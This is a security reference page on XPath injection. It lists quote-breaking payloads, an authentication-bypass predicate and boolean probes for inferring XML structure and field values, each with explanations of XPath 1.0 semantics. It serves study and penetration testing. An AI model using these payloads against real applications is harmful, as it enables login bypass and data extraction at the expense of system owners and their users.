---
title: XPath Injection
description: >-
  XPath 1.0 predicate probes, boolean decisions, node inspection, and string functions for XML-backed search or authentication.
icon: sitemap
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# XPath Injection

## XPath Injection — Predicates & Boolean Queries

{% hint style="info" %}
**What is XPath Injection?**

XPath injection occurs when input becomes part of an XPath expression rather than a literal value. It can change which XML nodes match a query or expose document structure through boolean results. Quote style, XML namespaces, expression version, and the application's response handling determine which probes are meaningful.
{% endhint %}

<details open>

<summary>Quote Context & Boolean Controls</summary>

The following fragments assume an XPath 1.0 predicate constructed as //user[name='INPUT']. They are not complete standalone XPath expressions.

{% code title="Break a single-quoted value with a true condition" overflow="wrap" %}
```text
' or 'a'='a
```
{% endcode %}

{% code title="Use a false condition as a control" overflow="wrap" %}
```text
' and 'a'='b
```
{% endcode %}

{% code title="Repeat in a double-quoted context" overflow="wrap" %}
```text
" or "a"="a
```
{% endcode %}

Use only when the application wraps input in double quotes.

{% code title="Preserve a surrounding conjunction" overflow="wrap" %}
```text
' or (true()) or 'a'='b
```
{% endcode %}

XPath's and operator binds more tightly than or; inspect the full expression before relying on a bypass.

</details>

<details open>

<summary>Complete Query Comparisons</summary>

These are full expressions for an XML fixture with user/name fields. Adapt element names to the real document. XPath does not use SQL -- comments.

{% code title="Normal name lookup" overflow="wrap" %}
```text
//user[name='demo']
```
{% endcode %}

{% code title="Always-true name predicate" overflow="wrap" %}
```text
//user[name='' or true()]
```
{% endcode %}

{% code title="Always-false name predicate" overflow="wrap" %}
```text
//user[name='' and false()]
```
{% endcode %}

{% code title="Username and password predicate precedence" overflow="wrap" %}
```text
//user[name='' or true() or 'a'='b' and password='invalid-marker']
```
{% endcode %}

The true disjunct makes the whole predicate true. Whether that becomes an authentication bypass depends on how returned nodes are used.

</details>

<details open>

<summary>Boolean Structure Decisions</summary>

Use these as standalone expressions when possible; otherwise place the boolean inside the application's predicate injection context.

{% code title="Check whether matching nodes exist" overflow="wrap" %}
```text
boolean(//user)
```
{% endcode %}

{% code title="Count known user nodes" overflow="wrap" %}
```text
count(//user) > 0
```
{% endcode %}

{% code title="Measure the root element name" overflow="wrap" %}
```text
string-length(name(/*)) > 4
```
{% endcode %}

{% code title="Compare the first root-name character" overflow="wrap" %}
```text
substring(name(/*), 1, 1) = 'u'
```
{% endcode %}

{% code title="Inspect whether a namespace is present" overflow="wrap" %}
```text
string-length(namespace-uri(/*)) > 0
```
{% endcode %}

Unprefixed element names in XPath 1.0 match no-namespace elements; namespaced documents need a resolver or local-name() comparisons.

</details>

<details open>

<summary>String & Node Selection</summary>

XPath positions are one-based. Parentheses change whether an index applies to the whole result set or to each location step.

{% code title="Select the first user in document order" overflow="wrap" %}
```text
(//user)[1]
```
{% endcode %}

{% code title="Compare a known field prefix" overflow="wrap" %}
```text
starts-with(string((//user/name)[1]), 'd')
```
{% endcode %}

{% code title="Measure a selected field" overflow="wrap" %}
```text
string-length(string((//user/name)[1])) > 3
```
{% endcode %}

{% code title="Build a string containing both quote types" overflow="wrap" %}
```text
concat("O", "'", "Reilly")
```
{% endcode %}

XPath 1.0 string literals do not support backslash escaping. concat() can combine separate quoted literals.

</details>

